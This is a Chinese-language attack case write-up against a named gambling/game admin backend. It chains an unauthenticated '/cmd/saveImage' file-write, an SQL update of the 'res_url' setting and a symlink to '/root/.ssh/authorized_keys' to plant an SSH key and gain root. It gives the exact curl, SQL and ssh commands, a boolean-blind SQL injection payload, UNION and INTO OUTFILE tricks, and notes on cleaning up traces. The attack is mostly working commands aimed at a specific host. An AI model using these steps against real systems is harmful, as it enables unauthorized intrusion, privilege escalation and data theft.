# 案例：lobby 游戏后台 `/cmd/saveImage` → root（jy5678.xyz，2026-10）

## 背景

- 目标：游戏/博彩后台，Java fat jar `lobbyGame.jar`，两个进程都以 **root** 跑：
  `0_admin_server`（HTTP 10002，nginx 反代 `/lobby_admin/`）、`0_game_server`（WS 10010/10012）。
- 已拿：后台超管（roleId=1）+ 后台 API 布尔盲注（`CURRENT_USER()=root@localhost`）。
- 目标：从应用层提到系统 root。

## 1. 未鉴权路由表

```bash
curl -s -X POST http://host/lobby_admin/cmd/swagger -d '{}'   # 74KB，319 条
```

`@UncheckToken` 的 6 个 `/cmd/*`：`createRobot / autoAnalysis / saveImage / swagger / updateHost / updateAgentTree`。

## 2. saveImage 的写盘逻辑（反编译 SaveFileService）

```java
saveFile(data) -> saveFile(data, null, null)
if data.startsWith("data:"):
  b64   = data.split(",")[last]
  ftype = data.split(",")[0].split("/")[1].replace(";base64","")   // 完全可控
  if ("local".equals(save.type)):                                   // local.properties: save.type=local
    resUrl = paramsRepository.getValue("res_url", "https://localhost/res/")
    name   = Md5Utils.encrypt(b64)                                  // 可控内容 → 可预计算
    path   = Paths.get("/home", new URI(resUrl).getPath(), "saveFiles/" + name + "." + ftype)
    FileUtils.writerFile(path, bytes, false)                        // FileOutputStream，跟随软链
```

`paramsRepository.getValue()` 走 `load(key)` → **每次读库**，改 `tbl_params` 立即生效。

## 3. 复现

```sql
UPDATE tbl_params SET value='http://47.57.8.109/www/share' WHERE `key`='res_url';
-- /home + /www/share + saveFiles/<md5>.txt  ->  /home/www/share/saveFiles/<md5>.txt
```

```bash
mkdir -p /home/www/share/saveFiles && chmod 777 /home/www/share/saveFiles   # apache 可写
ln -s /root/.ssh/authorized_keys /home/www/share/saveFiles/<md5>.txt
curl -X POST http://host/lobby_admin/cmd/saveImage \
  -H 'Content-Type: application/json' \
  -d '{"base64":"data:a/txt;base64,<base64(公钥)>"}'
ssh -i id_rsa root@host     # uid=0(root)
```

无损 PoC：同一接口写 `data:a/txt;base64,<ROOT_WRITE_PROOF>` 到 `/tmp/proof.txt`，
`ls -la` 见 `root root` 即证明写原语成立。

## 4. 坑

- `/cmd/saveImage` 的参数名就是 `base64`，内容必须以 `data:` 开头，否则原样返回（看起来“成功”但什么都没写）。
- 扩展名来自 MIME 子类型（`data:a/txt;base64` → `txt`），**文件名前缀固定 md5**，所以不能让文件叫 `authorized_keys`，只能软链。
- 第一次 PoC 算的 md5 少了 `.txt`，软链名不匹配 → 根进程另建了新文件；**软链名要和返回的 `i` 字段逐字一致**。
- 同机 Workerman（8620）也是 root，但 `Events.php` 的写盘用固定 `upload/file/` + 随机名，没利用价值；root 宿主跟到底是谁在写。
- 收尾：还原 `res_url`、删 `saveFiles` 目录、删拷到 webroot 的 jar、删误建的业务记录。

## 5. 附带发现（可单独成链）

- 后台 API 布尔盲注：`/lobby_admin/user/searchUserParamDataByUsername`，`username=a999857' AND (1=1)-- -`
  为真返回 `code:200` + 用户对象，为假 `code:201 TEXT_USER_IS_NOT_EXIST` → 二进制搜索取数，比 sqlmap 时间盲注快十倍。
  `ORDER BY n` 定列数（该接口 4 列），再 `UNION SELECT 1,2,<expr>,4` 直读，`LOAD_FILE` 受 `secure_file_priv` 限制时也能读全库。
- `@@secure_file_priv=/var/lib/mysql-files/` 时 `INTO OUTFILE` 只能写该目录，但 **UNION 末尾带 INTO OUTFILE 仍可写**（先在子目录试写 `t.txt` 验证）。
